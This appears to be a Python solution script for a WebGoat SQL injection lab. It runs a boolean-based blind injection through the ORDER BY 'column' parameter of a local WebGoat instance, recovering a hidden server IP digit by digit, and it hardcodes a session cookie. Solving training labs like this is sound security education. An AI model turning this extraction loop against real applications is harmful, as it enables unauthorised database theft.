import requests
import json

def ip_sqli():
    str_list = range(0, 10)  # 0~9
    base_url = "http://127.0.0.1:8080/WebGoat/SqlInjectionMitigations/servers?column="
    ip = ""
    headers = {
        "Host": "127.0.0.1:8080",
        "sec-ch-ua-platform": "\"Windows\"",
        "X-Requested-With": "XMLHttpRequest",
        "Accept-Language": "zh-CN,zh;q=0.9",
        "Accept": "*/*",
        "sec-ch-ua": "\"Chromium\";v=\"135\", \"Not-A.Brand\";v=\"8\"",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
        "sec-ch-ua-mobile": "?0",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "http://127.0.0.1:8080/WebGoat/start.mvc",
        "Accept-Encoding": "gzip, deflate, br",
        "Connection": "keep-alive",
        "Cookie": "JSESSIONID=83A3BC5527D4C48032E2813B19B4C6C9" 
    }
    print("正在爆破 webgoat-prd 的 IP...")
    # IP 三段式，猜 1~3 位
    for i in range(1, 4):
        for s in str_list:
            payload = (
                f"(case when (substring((select ip from servers where hostname='webgoat-prd'),{i},1)={s}) "
                f"then id else ip end)-- "
            )
            url = base_url + payload
            try:
                res = requests.get(url, headers=headers, timeout=10)
                resp = json.loads(res.text)
                # 返回第一条 id == 1 就代表猜对了
                if resp and len(resp) > 0 and str(resp[0]['id']) == '1':
                    ip += str(s)
                    print(f"第{i}位正确 → {s} | 当前IP：{ip}")
                    break
            except Exception as e:
                continue
    print("\n✅ 爆破完成！webgoat-prd IP：", ip)
if __name__ == '__main__':
    ip_sqli()